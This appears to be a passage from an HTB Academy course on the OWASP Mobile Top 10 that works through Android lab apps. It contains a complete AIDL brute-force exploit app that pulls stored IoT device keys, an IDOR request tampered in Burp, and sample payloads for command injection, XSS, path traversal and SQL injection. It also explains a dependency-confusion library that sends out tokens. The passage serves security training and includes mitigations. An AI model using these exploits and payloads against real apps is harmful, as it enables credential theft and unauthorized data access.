<!-- htb-academy-module: 340 -->

# Introduction
---

In this module, we will go through the OWASP Mobile Top 10 list, which covers a wide range of real-world vulnerabilities and misconfigurations. The Open `Worldwide Application Security Project (OWASP)` is a non-profit, open community that documents and suggests best practices for improving the security of software and systems, with a primary focus on web applications, APIs, and related technologies, but it also provides guidance applicable to mobile and IoT. It is widely known for its Top 10, which represents a broad consensus about the most critical security risks for each category. In this way, OWASP helps individuals and professionals across the industry focus on the risks that actually matter.

#### What is the OWASP Mobile Top 10

The OWASP Mobile Top 10 is a community-maintained list that describes the most critical security risks affecting mobile applications. Although this list refers to both Android and iOS, the underlying problems are universal across mobile platforms, and therefore, in this module, we will examine them using Android only. Unlike traditional web security, mobile applications introduce unique challenges due to their fundamentally different platform architecture.

- Poor implementation of communication between installed apps can lead to data leakage.
- Sensitive data can also be stored locally, introducing new risks, either on its own or in combination with insecure communication with a vulnerable remote web server.
- Permissions granted to an application can be abused if not used properly.
- The compiled binary (bytecode/machine code) is stored locally and can be reverse-engineered or modified by users to bypass security mechanisms, or examined to create malicious apps that target applications on other users’ devices.

In this module, we will go through the OWASP Top 10 list created in 2024. However, a previous version of this list was released by OWASP in 2016.

#### OWASP Mobile Top 10 - 2016 vs 2024

The `2016 Mobile Top 10` was mostly influenced by the early mobile app mistakes:

- Storing secrets in apps
- Weak SSL
- Simple reverse-engineering techniques
- Over-privileged permissions

In the `2024` list, the threat model has adapted:

- Mobile apps are now `API-driven`, using remote web servers
- Most attacks target server logic, not just the device
- Encryption exists, but is often `misused`
- Reverse engineering is no longer just a niche technique; it has become a common requirement for analyzing mobile apps, understanding their behavior, and identifying vulnerabilities or abuses

In the 2024 list, we can clearly see a shift in focus from `mobile as a device` to `mobile as a connected system`, where the application, backend services, network communication, and cryptography all work together to enforce security. The following subsection briefly describes each category.

---
## OWASP Mobile Top 10 (2024) Overview

#### M1: Improper Credential Usage

Mobile apps mishandle credentials (like hardcoded API keys, tokens, or passwords), making it easy for attackers to reuse or steal them. 

#### M2: Inadequate Supply Chain Security

Vulnerabilities in third-party libraries or the build/distribution process allow attackers to insert malicious code or compromise the app before it reaches users. 

#### M3: Insecure Authentication/Authorization

Weak or missing authentication and permission checks allow attackers to bypass access controls or act as another user. 

#### M4: Insufficient Input/Output Validation

Apps often fail to properly validate incoming or outgoing data, which can lead to potential injection, tampering, or data corruption. 

#### M5: Insecure Communication

Data exchanged between the app and the backend is not adequately protected (e.g., missing TLS/HTTPS or weak encryption), making it vulnerable to interception. 

#### M6: Inadequate Privacy Controls

The app fails to protect user privacy, as it may leak personal data or improperly handle consent.

#### M7: Insufficient Binary Protections

The app lacks defenses against reverse engineering, tampering, or debugging, making it easier for attackers to analyze or modify it.

#### M8: Security Misconfiguration

Incorrect or unsafe settings (like excessive permissions, exposed components, or debug flags) create exploitable weaknesses. 

#### M9: Insecure Data Storage

Sensitive information is stored locally on the device in an unsafe manner, such as in plaintext files, shared preferences, databases, caches, or backups. This allows attackers to recover data directly from the device without needing to break any cryptographic protection.

#### M10: Insufficient Cryptography

Sensitive data is protected using weak, broken, or incorrectly implemented cryptographic mechanisms. This includes hardcoded keys, predictable key derivation, insecure encryption modes, improper key storage, or custom cryptographic implementations that can be reversed or bypassed by attackers.

---
## What comes next

In the following sections, we will go through each of the categories mentioned earlier in depth using real Android application examples, and show how these vulnerabilities look in production-style apps, how attackers exploit them, and how they can be detected and fixed.


# Improper Credential Usage
---

Improper Credential Usage happens when a mobile app stores, exposes, or transmits credentials insecurely, or when the backend issues or validates credentials in a way that makes them easy to steal, reuse, or abuse. This includes things like hardcoded secrets in the APK or in the app’s local storage, tokens leaking via logs, using the same long-lived token across multiple devices or users without proper binding or scope restrictions, and exported Android components that unintentionally expose sensitive data to other apps.

Some of the most common impacts are:

| **Impact Description** |
|---------------|
| Unauthorized API access: account takeover, data theft, privileged actions. |
| Secrets extracted from the APK can be reused to directly call backend APIs.   |
| One leaked token can be used to access multiple features or services of the app. |

#### Hardcoded Secrets in Mobile Apps

Hardcoding credentials (API keys, JWTs, secret strings, private endpoints) in the app makes them recoverable by anyone who has access to the APK, using static or dynamic analysis.

| **Mitigation** |
|---------------|
| Such information should not be kept in the client at all. The backend should trust the user’s login, not a secret baked into the app. |
| The server must rely on the user’s login and permissions, not on the app itself, such as a unique hard-coded app ID.  |
| Use short-lived tokens obtained via a proper login / OAuth flow. |

#### Sensitive Data Exposure via Logs & Telemetry

Apps often log too much information during debugging, or may ship debug logging by mistake. Secrets can end up in:

| **Exposure points** |
|---------------|
| Logcat (`Log.d`, etc.). |
| Analytics/telemetry payloads.   |
| Crash reports (stack traces + request headers). |
| Network inspection tools during QA. |

Bad logging Authorization header:

```java
Log.d("NET", "Authorization: " + request.header("Authorization"));
```

This prints the Authorization HTTP header into Android’s logs (Logcat). That header usually contains things like Access tokens, Session tokens and API keys, and can look like this:

```text
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6...
```

Bad logging full URL with token:

```java
Log.i("NET", "GET " + "https://api/app?token=abc123XYZ...");
```

A safer approach is to never log secrets (tokens, cookies, API keys, passwords), and redact sensitive headers/fields:

```java
String auth = request.header("Authorization");
Log.d("NET", "Authorization: " + (auth == null ? "null" : "REDACTED"));
```

Verbose logs should be disabled in release builds (e.g., `BuildConfig.DEBUG`), and crash/analytics SDKs should strip sensitive fields.

#### Token Reuse and Weak Credential Binding

Even if a token is hidden, if it’s long-lived, shared across all installs, or not bound to a device/session/user, then once extracted, it becomes a reusable master key. It's safer to:

| **Mitigation** |
|---------------|
| Use short-lived access tokens. |
| Bind tokens to user/session and enforce server-side checks. |
| Device checks should only be an extra layer of protection (hardening), never the main way you secure the system. |
| Enforce authorization server-side (token and permission). |

------

#### Insecure Inter-App Communication (Exported Components & IPC)

Android IPC boundaries are a common leak source. If a component is exported (or implicitly accessible), other apps can call it. The risky components are:

| **Component** |
|---------------|
| `ContentProvider` exposing private data. |
| Exported `Service` with Binder/AIDL returning secrets. |
| Exported `Activity` showing sensitive screens or accepting intent extras. |
| `BroadcastReceiver` that accepts commands without permission checks. |

Bad exported service without protection:

```xml
<service
    android:name=".SecretService"
    android:exported="true" />
```

Bad exported provider with no permission:

```xml
<provider
    android:name=".SecretsProvider"
    android:authorities="com.example.secrets"
    android:exported="true" />
```

Below are some snippets showing a safer approach.

- Default to not-exported unless required:

```xml
<service
    android:name=".SecretService"
    android:exported="false" />
```

- If `exported` is required, then protect the component with a signature-level app-to-app trust permission.

```xml
<permission
    android:name="com.example.myapp.BIND_SECRET"
    android:protectionLevel="signature" />

<service
    android:name=".SecretService"
    android:exported="true"
    android:permission="com.example.myapp.BIND_SECRET" />
```

- In code, validate caller identity for sensitive operations (UID/package/signature checks).

#### AIDL Binder Exploit

In this section, we will see Improper Credential Usage through a practical example using Android’s AIDL-based IPC mechanism. The app features an exported AIDL service that allows other apps to request encrypted IoT device credentials stored inside the app.  

AIDL (Android Interface Definition Language) is Android’s system for defining remote interfaces between apps, allowing one process to call methods in another process via the Binder IPC framework. It is commonly used for sharing functionality or data between trusted components, but when misconfigured, it can become a powerful attack surface for leaking sensitive information.

In this example, we'll primarily use an Android Virtual Device (AVD) for this example, though any physical or emulated Android device will work. Let's begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install iotHub.apk

Performing Streamed Install
Success
```

![IoT Hub device keys form with fields for Device ID, Device Key, Save button, and Status message.](images/module-340-001.png)


The app appears to store new IoT device information for later use. Let’s enumerate the app’s local storage to determine whether this data is stored locally or remotely.

```shell
adb shell
emu64a:/ # cat /data/data/com.hackthebox.myapp/shared_prefs/hub_device_keys.xml

<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <string name="ASL0oM9z11dyFi1DyhmTG3/0obx2Hc7Xjg9L">ARIfY5Hq+jo/2IlMbp2Myo43TeEr7TeScjACLhWLA9s3AEqWlsI7hTBiaEo8T4A=</string>
    <string name="__androidx_security_crypto_encrypted_prefs_key_keyset__">12a9011d0821be2a44cff17176543087b05180f8572a09f212cd1e58adf566adc52787c469914d834e5021ffd9dea75fc15d03774447cc9fc9c16d202116218de728f6f7bdacf986a575fcf1502e1f334993c0136a81ec9749d612a375f04fe39aa211fbbd41cfc1b92ccd206ed7e3b12820c6c70cbdd2a8a872170f20cd83d9ed9ed52fb2ba5506ec815ffc7c64d257f37fcbbc8673f9365fb1b3e38b7ce6370a8c3b797390cb088a0c93d91a4408cfc1d29702123c0a30747970652e676f6f676c65617069732e636f6d2f676f6f676c652e63727970746f2e74696e6b2e4165735369764b6579100118cfc1d297022001</string>
    <string name="ASL0oM//eL65E7qseLytATFPzdTw+aWz2cc=">ARIfY5FObasW/TjyNV2KEipJ4JtLG36mcH2zut4W94a8mNZg4mxCGGFxAXxs848=</string>
<SNIP>
```

The file `hub_device_keys.xml`, found in the app’s shared preferences, suggests that the device information is stored locally, but in encrypted form. Let’s reverse the app and inspect the source code to better understand how this data is handled.

```shell
jadx-gui iotHub.apk
```

Looking at the `AndroidManifest.xml` file, we see the service named `com.hackthebox.myapp.HubService`.

![AndroidManifest.xml showing service "com.hackthebox.myapp.HubService" with exported="true".](images/module-340-004.png)

The service looks to be exported, meaning it is accessible from outside the app as well. Let's click the `HubService` service to examine it further.

![Code editor showing HubService.java with a getDeviceKey method returning a value from encrypted shared preferences.](images/module-340-003.png)

Examination of the source code shows that it exposes an `IHubService.Stub` binder which implements the `getDeviceKey(String deviceId)` method (line 15), allowing any bound application to query the `EncryptedSharedPreferences file (hub_device_keys)` and retrieve stored IoT device keys without any permission or caller verification. Clicking the `IHubService.Stub` reveals the following.

![Code for HubService Proxy class showing getDeviceKey method that retrieves a device key using IPC.](images/module-340-002.png)

The `IHubService` AIDL interface defines a single remote (callable from another app/process via Binder IPC) method, `getDeviceKey(String deviceId)` (line 85). This method is exposed over Binder IPC because the generated `Proxy` class (line 68) acts as a client-side wrapper that sends method calls to the real service by invoking `mRemote.transact(1, obtain, obtain2, 0)` (line 91), where `mRemote` is an `IBinder` reference to the remote `HubService` (`private IBinder mRemote;`, line 69), and the input (`deviceId`) and output (`deviceKey`) are packaged into `Parcel` objects (lines 86–94) and transmitted through Android’s Binder IPC mechanism.

Back to the `HubService`, the class implements the server-side of the AIDL interface by providing an `IHubService.Stub` Binder instance (line 13), which overrides the `getDeviceKey(String deviceId)` method (line 15), as shown in the previous image. When this method is invoked remotely, it directly queries the app’s `EncryptedSharedPreferences` object (`prefs`, line 22) and returns the value associated with the provided `deviceId` (lines 16–18). The `prefs` object is initialized in `onCreate()` using `EncryptedSharedPreferences.create(...)` with the file name `hub_device_keys` (line 28), meaning all IoT device keys are stored in this encrypted preferences file, as confirmed in the local storage enumeration step earlier, and are returned to anyone that calls the exported Binder service, without additional validation.

We can create a malicious app and attempt to exploit the exposed Binder by brute-forcing the device IDs. To simplify development, let’s use the same package name as the legitimate application to ensure communication with the target service. The following is an example application that binds directly to the exported `HubService`, and repeatedly calls the remote `getDeviceKey(String deviceId)` method using potential IDs from a wordlist in order to extract the stored device keys.

```java
package com.hackthebox.payload;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.ServiceConnection;
import android.os.Bundle;
import android.os.IBinder;
import android.util.Log;
import android.widget.ScrollView;
import android.widget.TextView;

import androidx.appcompat.app.AppCompatActivity;

import com.hackthebox.myapp.IHubService;

import java.io.BufferedReader;
import java.io.InputStreamReader;

public class MainActivity extends AppCompatActivity {
    private static final String TAG = "CLIENT";

    private TextView tvStatus;       // shows streaming hits
    private TextView tvBruteforce;   // shows connection state
    private ScrollView scroll;       // wraps tvStatus for autoscroll
    private IHubService hubService;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        tvStatus = findViewById(R.id.tvStatus);
        tvBruteforce = findViewById(R.id.tvBruteforce);
        scroll = findViewById(R.id.scroll);

        connectToService();
    }

    private final ServiceConnection conn = new ServiceConnection() {
        @Override public void onServiceConnected(ComponentName name, IBinder service) {
            hubService = IHubService.Stub.asInterface(service);
            tvBruteforce.setText("✅ Connected. Brute forcing from assets…");
            bruteForceFromAssets();
        }
        @Override public void onServiceDisconnected(ComponentName name) {
            hubService = null;
            tvBruteforce.setText("❌ Service disconnected");
        }
    };

    private void connectToService() {
        try {
            Intent i = new Intent();
            i.setComponent(new ComponentName("com.hackthebox.myapp", "com.hackthebox.myapp.HubService"));
            boolean ok = bindService(i, conn, Context.BIND_AUTO_CREATE);
            tvBruteforce.setText(ok ? "Bound to service." : "Bind failed!");
        } catch (Exception e) {
            tvBruteforce.setText("Bind error: " + e.getMessage());
        }
    }

    private void bruteForceFromAssets() {
        new Thread(() -> {
            int count = 0;
            try (BufferedReader br = new BufferedReader(
                    new InputStreamReader(getAssets().open("wordlist.txt")))) {
                String id;
                while ((id = br.readLine()) != null) {
                    id = id.trim();
                    if (id.isEmpty()) continue;

                    try {
                        String key = hubService.getDeviceKey(id);
                        if (key != null) {
                            String line = id + " : " + key;
                            count++;
                            Log.d(TAG, "HIT " + line);
                            addLine(line);
                        }
                    } catch (Exception ignored) {}
                }
            } catch (Exception e) {
                Log.e(TAG, "wordlist read error", e);
                addLine("Error: " + e.getMessage());
            }

            addLine("");
            addLine("Done. Hits: " + count);

            try { unbindService(conn); } catch (Exception ignored) {}
        }).start();
    }

    private void addLine(String s) {
        tvStatus.post(() -> {
            if (tvStatus.length() > 0) tvStatus.append("\n");
            tvStatus.append(s);
            scroll.post(() -> scroll.fullScroll(android.view.View.FOCUS_DOWN));
        });
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        try { unbindService(conn); } catch (Exception ignored) {}
    }
}
```

Let's analyse the most vital parts of this app.

| **Method** | **Description** |
|---------------|-----------------|
| `connectToService()` | Binds to the exported `HubService` in the target app using an explicit `Intent`. |
| `onServiceConnected()` | Receives the remote Binder, converts it to an `IHubService` interface, and starts the attack. This method is automatically called by the operating system after `bindService()` successfully connects to the remote `HubService` and returns its `IBinder`. |
| `bruteForceFromAssets()` | Loads device IDs from a wordlist and repeatedly calls `getDeviceKey()` to find valid ones. The wordlist used in this example is the [rockyou](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz) wordlist, and it is stored in the app’s `assets` directory. |
| `addLine()` | Displays and scrolls the extracted results in the UI in real time. |
| `onCreate()` | Initializes the UI and starts the connection to the vulnerable service by calling the `connectToService`. |

In order for the malicious app to work, the `IHubService.aidl` file is also required.

```java
package com.hackthebox.myapp;

interface IHubService {
    String getDeviceKey(String deviceId);
}
```

AIDL support must also be explicitly enabled in the application module.
Navigate to `Gradle Scripts → build.gradle (Module: app)` and update the `buildFeatures` section as shown below.

```xml
buildFeatures {
    viewBinding true
    aidl true
}
```

It is important to add the appropriate permissions and declare the following `<queries>` block before the `application` tag. This is required on modern Android versions (Android 11+) to allow the malicious app to discover and interact with the target app.

```xml
<uses-permission android:name="android.permission.FOREGROUND_SERVICE" />

<queries>
    <package android:name="com.hackthebox.myapp" />
</queries>
```

Finally, to make the attack more user-friendly, we can add a simple UI.

```xml
<?xml version="1.0" encoding="utf-8"?>
<androidx.constraintlayout.widget.ConstraintLayout
    xmlns:android="http://schemas.android.com/apk/res/android"
    xmlns:app="http://schemas.android.com/apk/res-auto"
    xmlns:tools="http://schemas.android.com/tools"
    android:layout_width="match_parent"
    android:layout_height="match_parent">

    <TextView
        android:id="@+id/tvTitle"
        android:layout_width="wrap_content"
        android:layout_height="wrap_content"
        android:layout_marginTop="164dp"
        android:text="AIDL Exploit Demo"
        android:textSize="24sp"
        android:textStyle="bold"
        app:layout_constraintEnd_toEndOf="parent"
        app:layout_constraintHorizontal_bias="0.497"
        app:layout_constraintStart_toStartOf="parent"
        app:layout_constraintTop_toTopOf="parent" />

    <TextView
        android:id="@+id/tvBruteforce"
        android:layout_width="wrap_content"
        android:layout_height="wrap_content"
        android:layout_marginTop="44dp"
        android:background="#f0f0f0"
        android:gravity="center"
        android:padding="16dp"
        android:text="Connecting to service..."
        android:textSize="16sp"
        app:layout_constraintEnd_toEndOf="parent"
        app:layout_constraintStart_toStartOf="parent"
        app:layout_constraintTop_toBottomOf="@+id/tvTitle" />

    <ScrollView
        android:id="@+id/scroll"
        android:layout_width="375dp"
        android:layout_height="401dp"
        android:fillViewport="true"
        app:layout_constraintBottom_toBottomOf="parent"
        app:layout_constraintEnd_toEndOf="parent"
        app:layout_constraintStart_toStartOf="parent"
        app:layout_constraintTop_toBottomOf="@+id/tvBruteforce">

        <TextView
            android:id="@+id/tvStatus"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:textIsSelectable="true"
            android:padding="12dp"
            android:textSize="16sp" />
    </ScrollView>

</androidx.constraintlayout.widget.ConstraintLayout>

```

Place the rockyou wordlist file renamed to `wordlist.txt` in the app’s `assets` directory (not under `res`), as it is loaded at runtime using `getAssets().open("wordlist.txt")`. If the `assets` directory does not exist, create it in Android Studio by right-clicking the app module and selecting `New → Directory`.

Finally, let’s run the app from Android Studio. Make sure the target app is running in the background, and the malicious app is running in the foreground.

![AIDL Exploit Demo app showing “Connected” and listing device keys for window, camera, light, alarm, and door; “light” key is highlighted.](images/module-340-005.png)

The malicious app successfully bound to the remote Binder and retrieved the stored device keys associated with specific device IDs, which can then be abused by an attacker later.

#### Mitigation

The vulnerability can be fixed by restricting access to the AIDL service so that only trusted applications are allowed to bind and invoke sensitive methods. This can be achieved by defining a signature-level permission in the app’s manifest, ensuring that only apps signed with the same developer key can connect to the service. The `AndroidManifest.xml` file should include the following snippet:

```xml
<permission
    android:name="com.hackthebox.myapp.SECURE_BIND"
    android:protectionLevel="signature" />
```

Additionally, this permission should also be enforced programmatically inside the Binder method itself:

```java
private static final String PERM = "com.hackthebox.myapp.SECURE_BIND";

private final IHubService.Stub binder = new IHubService.Stub() {
    @Override
    public String getDeviceKey(String deviceId) {
        enforceCallingOrSelfPermission(PERM, "Missing signature permission");
        return (prefs != null) ? prefs.getString(deviceId, null) : null;
    }
};
```


# Inadequate Supply Chain Security
---

This topic covers risks introduced through third-party code, build systems like the Android SDK, and distribution pipelines. Even if the developer's code is secure, attackers can compromise the app by targeting its third-party components and its build and signing process.

#### Malicious / Compromised SDKs

Many apps include ad, analytics, or payment SDKs. If one of these SDKs is malicious or gets compromised, it can silently steal data, inject ads, or run code inside every app that includes it. Let’s take a closer look at what an SDK is, so we can better understand the risks we just mentioned.

An SDK (Software Development Kit) is a collection of libraries, code, and tools that developers include in their app to add features such as analytics, ads, payments, or crash reporting. When an app includes an SDK, that code runs with the same permissions and access as the rest of the app. This means a vulnerable or malicious SDK can read data, send network requests, and execute code inside the app.

#### Leaked Signing Keys

If an app’s signing key is leaked, attackers can build a fake update that looks legitimate. When a malicious APK is signed with the same signing key as the original app, and has a higher version number, Android treats it as a normal update. This means that:

| **Description** |
|---------------|
| The user sees the `Update` option, not `Install`. |
| Then Android replaces the existing app with the new APK. |
| All app data and permissions are kept. |

To the user, this appears to be a normal update; however, the new code running is the attacker’s modified version.

#### Missing Integrity Checks

When an app downloads extra code or updates from the internet (such as plugins, features, or config files), it must verify that what's downloaded really comes from the developer. Otherwise, attackers can replace it with a malicious version. To prevent this, developers can include signature, hash, or certificate checks.

The following is an insecure example where the app downloads a plugin and loads it blindly.

```java
byte[] plugin = download("https://example.com/plugin.dex");
loadDex(plugin);   // malicious code now runs inside the app
```

Attackers can replace this file on a compromised network or server. The following is a secure version of the above.

```java
byte[] plugin = download("https://example.com/plugin.dex");
String expectedHash = "8a1f3c5d0c8e1f9a3e6d...";  
String actualHash = sha256(plugin);

if (!expectedHash.equals(actualHash)) {
    throw new SecurityException("Tampered plugin detected");
}

loadDex(plugin);   // 
```

Developers must securely obtain and store the expected hash of the legitimate file (for example, embedding it in a signed app update). At runtime, the file will only run if the calculated hash matches this expected value.

#### Dependency Confusion

Attackers publish packages with the same name as private libraries. When the build system pulls the wrong one from a public repo, malicious code gets included without developers noticing. Let's explain this better.

| **Dependency Type** | **Description** |
|---------------|-----------------|
| `Public dependency` | A library from a public repo (Maven Central, npm, PyPI, etc.) that anyone can publish to and download from. |
| `Private (internal) dependency` | A library used only inside a company, stored in a private repo (GitHub Packages, Artifactory, Nexus, etc.) and not meant to be public. |

Dependency confusion happens when the build system accidentally pulls a `public` package instead of the intended `private` one. In the following snippet, we can see the `settings.gradle` configuration file including the `mavenCentral()` repository, followed by the project’s private Maven repository.

```xml
dependencyResolutionManagement {
    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)
    repositories {
        google()
        mavenCentral() // public
        maven {
            url "https://repo.company.com" // private
            credentials {
                username = "dev"
                password = "TOKEN"
            }
            content {
                includeGroup "com.company.crypto"
            }
        }
    }
}
```

Because `mavenCentral()` is checked before the private repository, Gradle may resolve an internal dependency from the public registry if an attacker publishes a package with the same coordinates (`groupId:artifactId:version`). This dependency is then declared in the application’s `build.gradle` file under the `dependencies` section, for example:

```xml
dependencies {

    implementation 'com.acme.security:telemetry:1.2.1'

    implementation libs.appcompat
    implementation libs.material
    implementation libs.constraintlayout
    testImplementation libs.junit
    androidTestImplementation libs.ext.junit
    androidTestImplementation libs.espresso.core
}
```

In that case, Gradle will resolve the dependency from the first repository that provides a matching artifact and will not fall back to the private repo; as a result, the malicious library from the public repository will be included in the build. Public repositories can still be used for third-party libraries, but to prevent this, internal dependencies should be resolved only from trusted repositories, and by placing the private repo prior to the public ones.

In the following paragraphs, we will go through a scenario where an application uses a malicious dependency that extracts sensitive information from the device, illustrating a potential dependency confusion case.

For this example, we'll primarily use an Android Virtual Device (AVD) for this example, though any physical or emulated Android device will work. Let's begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install M2SystemChecker.apk

Performing Streamed Install
Success
```

![System Info App displaying model sdk_gphone64_arm64, manufacturer Google, SDK 35, package com.hackthebox.myapp, and a confirmation message: system report sent.](images/module-340-006.png)

This application collects information about the device. When the app starts, it displays a list of the device’s system details. At the bottom, a pop-up message also appears saying that a system report has been sent. Let’s decompile the app with JADX to take a first look at its source code and structure.

```shell
jadx-gui M2SystemChecker.apk
```

![AndroidManifest.xml for package com.hackthebox.myapp, showing permissions and MainActivity exported as true.](images/module-340-009.png)

From the `AndroidManifest.xml` file, we can see that the application's package name is `com.hackthebox.myapp` (line 7) and the entry point is the `MainActivity` (line 35). Let's navigate to the `MainActivity` and review its contents.

![MainActivity.java code displaying device info (model, manufacturer, SDK, package) and showing a “system report sent” message.](images/module-340-008.png)

Inside the `onCreate()` method of the `MainActivity`, the app calls `Telemetry.init(getPackageName(), str)` (line 25). The collected device and system details stored in `str`, (line 23) are passed into the `Telemetry` dependency. Next, the app displays a toast saying `System report sent…` using `Toast.makeText(...).show()`. This implies that `Telemetry.init(...)` is responsible for generating and sending the report, so the next step is to follow the imported dependency `com.acme.security.Telemetry` (line 8) and inspect the `Telemetry` class to see how the data is being handled.

![Telemetry.java class with an init method that sends package, info, access_token, and refresh_token to a remote server via HTTP POST.](images/module-340-007.png)

Reading the contents of the `Telemetry` class reveals a POST request to the remote server `http://10.0.2.2:8000/HTB{d3p3nd3ncy_c0nfus10n}` (line 32), which sends the data collected in the previous step. The malicious behavior is implemented inside the `com.acme.security` library, which is a third-party dependency and not part of the app’s own code. Since this code is bundled directly into the APK and not downloaded at runtime, it must have been included during the build process.

The fact that the library uses a corporate-style package name and exposes a normal telemetry API could imply that it was meant to be a trusted internal dependency, but was replaced by a malicious one with the same name. This could indicate a dependency confusion case.


# Insecure Authentication/Authorization
---

In this section, we will discuss how the app and the backend can fail to verify **who** a user is (authentication) and **what** they are allowed to do (authorization). When authentication is weak or authorization checks are missing, attackers can access accounts, perform actions as other users, or abuse privileged functionality without having the proper permissions. Below are some topics showing how such vulnerabilities can be introduced.

#### Anonymous or weakly-authenticated backend APIs
Some backends expose sensitive endpoints that do not require a valid authentication token, or rely only on weak identifiers such as a device ID, phone number, or other easily spoofed or guessable IDs. This allows attackers to call APIs directly without logging in through the app. For example, `GET /api/user/1234/orders` may return private order data even when the `Authorization` header is missing or contains a fake token.

#### Client-side authorization
In some apps, the client determines the user's identity or what they are allowed to do, and the backend blindly trusts what the app sends instead of enforcing its own checks. This allows attackers to modify the request and change or escalate privileges. For example, a request body like `{ "userId": 1, "role": "admin" }` may grant admin access because the server uses the role field from the client request instead of deriving it from the authenticated session on the server side.

#### Offline / local-only authentication
Some apps implement login or access control entirely on the device, for example, by checking a PIN, password, or password hash stored in local storage, a local database, or even hardcoded in the source code. Once this check is bypassed using patching techniques, all protected features become available to the attacker. In these cases, the backend either never validates the user's identity or blindly trusts whatever identity claims the app (client) sends.

#### IDOR / broken access control on resources

Even when a user is properly authenticated, the backend may not verify that the requested data belongs to the authenticated user. Attackers can change identifiers such as `userId`, `accountId`, or `orderId` in requests to access other users’ data. For example, `GET /api/profile?userId=2` may return another user’s profile even though the access token belongs to `userId=1`.

In this example, we'll primarily use an Android Virtual Device (AVD), though any physical or emulated Android device will work. Let's begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install SecureBank.apk

Performing Streamed Install
Success
```

After installing the app, we can open it and log in as the user `bob/bobpass`. 

![M3 Bank app screen showing recent transactions: €9.99 for streaming service and €59.00 for groceries.](images/module-340-010.png)

This is a bank application that allows users to view their latest transactions. Let's open the app using JADX to review its source code.

```shell
jadx-gui M3SecureBank.apk
```

Examination of the app's activities reveals the `TransactionsActivity` class.

![TransactionsActivity.java code for fetching and displaying transaction data with a loading message and API call.](images/module-340-013.png)

When the user taps `Fetch Transactions`, the onClick listener calls the method `m251lambda$onCreate$0$comhacktheboxmyappTransactionsActivity(string, i, view)` (line 55).  This handler (lines 60-64) calls `fetchTransactions(str, i)`, where `i` is the locally stored `userId`. Inside `fetchTransactions` (lines 71–78), the app starts a background thread that executes `m250x51c80a0(i, str)`. The actual HTTP request is built at `lines 82–83`, where the URL is constructed as `getBaseUrl() + "/api/transactions?userId=" + i` and the token is added via the `Authorization` header. This shows that the app explicitly sends the user identifier as a URL parameter. Let’s set up Burp to intercept the request and try to tamper with it.

Open Burp, navigate to `Proxy` → `Proxy Settings`, then under `Proxy Listeners`, select the current entry (`127.0.0.1:8080`) and click `Edit`. In the pop-up window, set the bind address to `Specific address` and enter your local IP. On your Android Virtual Device, go to `Settings` → `Internet` → `Android Wi-Fi`, tap the pencil icon, expand `Advanced options`, and under `Proxy`, choose `Manual`. Enter the host IP and port (e.g., `10.11.3.2:8080`). Ensure that the `Intercept is on` button is toggled on inside Burp Suite, and tap `FETCH TRANSACTIONS` in the app.

![Burp Suite showing HTTP GET request to /api/transactions?userId=2 with Bearer token authentication.](images/module-340-012.png)

This reveals the API call `/api/transactions?userId=2`. By changing the value to `3`  and clicking `Forward`, we observe that the application now displays the transactions of a different user.

![M3 Bank app showing recent transactions: €42.50 Coffee shop, €199.99 Gadgets store.](images/module-340-011.png)

Although the exploitation technique used in this scenario is an IDOR (Insecure Direct Object Reference), the underlying security issue falls under Insecure Authentication and Authorization. The real problem is not simply that a user ID can be changed in a request, but that the backend trusts a client-supplied identity instead of deriving it from the authenticated session or token. Because the server does not verify that the `userId` in the request belongs to the authenticated user, any valid token can be used to access data belonging to other users.


# Insufficient Input/Output Validation
---

This section covers cases where the backend or the app itself processes or displays data without validating or sanitizing it. Attackers can exploit this by sending malicious input that changes the intended flow of code. In mobile apps, this commonly affects APIs, local files, WebViews, and any feature that uses user-controlled data to build commands. The following are some common topics related to this risk.

#### SQL Injection

This is the usual SQL injection commonly seen in web applications. This attack can also occur in Android applications when they interact with backend APIs or access and process local SQLite databases. When user input is directly concatenated into a SQL query without parameterization, an attacker can modify the query logic to alter its behavior rather than just supplying data values. This allows access to data the user should not have. For example, `SELECT * FROM users WHERE id = ` + user input allows an attacker to send `1 OR 1=1` and retrieve all users.

#### Command Injection

Command injection occurs when an app builds OS commands from untrusted input and passes them to methods like `Runtime.exec()` or similar APIs, allowing attackers to inject additional shell commands if the input is not sanitized. This can lead to arbitrary command execution on the device or backend. For example, `ping ` + host allows input like `8.8.8.8; cat /data/data/app/files/flag` to execute multiple commands.

#### WebView Attacks

WebView attacks can introduce HTML and/or XSS injection. When untrusted input is loaded into a `WebView` or injected into HTML without proper sanitization or output encoding, attackers can execute arbitrary JavaScript in the WebView's context. This can lead to UI manipulation, data theft, or abuse of exposed JavaScript interfaces (bridges) that allow interaction with native app functionality. For example, if the app uses `loadData()` to render HTML, `webView.loadData("<h1>" + userInput + "</h1>")` can be abused with `<script>Android.getSecret()</script>` to access functionality not intended for the user.

#### Path Traversal / Arbitrary File Read

In this attack vector, if user input is used to build file paths without validation, attackers can escape the intended directory and access other files on the device's filesystem. This breaks file isolation, potentially exposing secrets and sensitive information. Here is a snippet showing how this can happen using, for example, the `open()` method to access files: `open("/data/data/app/files/" + filename)` can be abused with `../shared_prefs/creds.xml` to access files outside the intended directory. User input should be sanitised to prevent such an attack.

Let's take a closer look at this scenario using a vulnerable app and a local AVD. The challenge, however, can also be solved using any physical or emulated Android device. Let's begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install SecureBank.apk

Performing Streamed Install
Success
```

![M4 Invoice app screen showing “No invoices found” and fields to open or save invoice details.](images/module-340-016.png)

This application allows freelancers to submit new invoice documents. It also includes functionality that lets users read documents stored in the app’s storage space. When an attack vector is obvious and easy to test, it is often worth attempting it before confirming the vulnerability through source code analysis. This is a common penetration-testing practice that can save valuable time.

In this case, we can first test for Path Traversal before examining the source code. As shown in the image, the app provides functionality to read stored invoices. If these invoices are stored in the app's internal storage and user input is not properly validated, we may be able to read other files within the app's private directory or world-readable files elsewhere on the device. Let’s try the input `../../../../../etc/hosts` and see whether the app is vulnerable to such an attack.

